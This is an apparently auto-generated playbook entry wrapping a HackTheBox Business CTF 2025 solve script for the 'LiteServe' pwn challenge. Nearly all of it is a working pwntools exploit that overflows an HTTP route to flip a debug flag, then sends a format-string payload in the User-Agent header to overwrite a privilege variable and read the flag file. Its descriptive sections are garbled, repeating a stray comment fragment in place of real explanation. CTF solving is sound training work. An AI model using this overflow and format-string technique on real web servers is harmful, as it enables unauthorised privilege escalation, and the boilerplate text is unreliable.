# htb

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-CC8FBE80E7486B0B`
> Repository: hackthebox/business-ctf-2025
> Original path: pwn/LiteServe/htb/solve.py
> Source: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/pwn/LiteServe/htb/solve.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `mitigations`
**Platform:** Business CTF 2025
**Difficulty:** 

## Description

!/usr/bin/env python3 overflow ctx->debug

## Concept

!/usr/bin/env python3 overflow ctx->debug

## Objective

Use the documented htb script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- htb
- binary_exploitation
- Python

## Tools

curl, python, pwntools, checksec

## Phases

### analysis: Review the documented script

!/usr/bin/env python3 overflow ctx->debug

**Expected:** The script's inputs and assumptions match the target.

### exploitation: htb

Run the documented htb script with challenge-specific values.

```python
#!/usr/bin/env python3
import socket
from pwn import *
context.terminal = ["tmux", "splitw", "-h"]

_bin = "../challenge/server"
elf = ELF(_bin, checksec=False)
context.binary = elf

ip = "localhost"
port = 1337

sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
sock.connect((ip, port))

def send_req_pload(route, headers={}):
  request = b"GET " + route + b" HTTP/1.1\r\n"
  for key, value in headers.items():
    if isinstance(key, str): key = key.encode()
    if isinstance(value, str): value = value.encode()
    request += key + b": " + value + b"\r\n"
  request += b"\r\n"
  sock.sendall(request)

# overflow ctx->debug
route = b"pepe.html"
route += b"A" * (33 - 4) # "html" len = 4

target = elf.sym.PRIV_MODE
value = b"ON\x00\x00"

# fmt str to overwrite global var PRIV_MODE to ON
writes = {target : value}

header_pload = b"curl" # "/" missaligns the payload - skip it since its not being checked

# use this to find the offset ( = 8 )
#header_pload += b"AAAAAAAA%8$p"

# for some reason, only "short" works correctly (or "int")
header_pload += fmtstr_payload(8, writes, write_size="short", numbwritten=len(header_pload))

headers = {"Connection": "close", "User-Agent": header_pload}

# overwrite ctx->debug & fmt string payload
send_req_pload(route, headers=headers)

# Close the socket
sock.close()

# get flag now that TESTING_MODE is ON and .txt extension is allowed
import requests
r = requests.get(f"http://{ip}:{port}/flag.txt")
print(f"flag = {r.text}")
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `hackthebox/business-ctf-2025`
- Path: `pwn/LiteServe/htb/solve.py`
- Commit: `2fe100549cd0f344d2fd4bb055fb4df0679aecec`
- URL: https://github.com/hackthebox/business-ctf-2025/blob/2fe100549cd0f344d2fd4bb055fb4df0679aecec/pwn/LiteServe/htb/solve.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
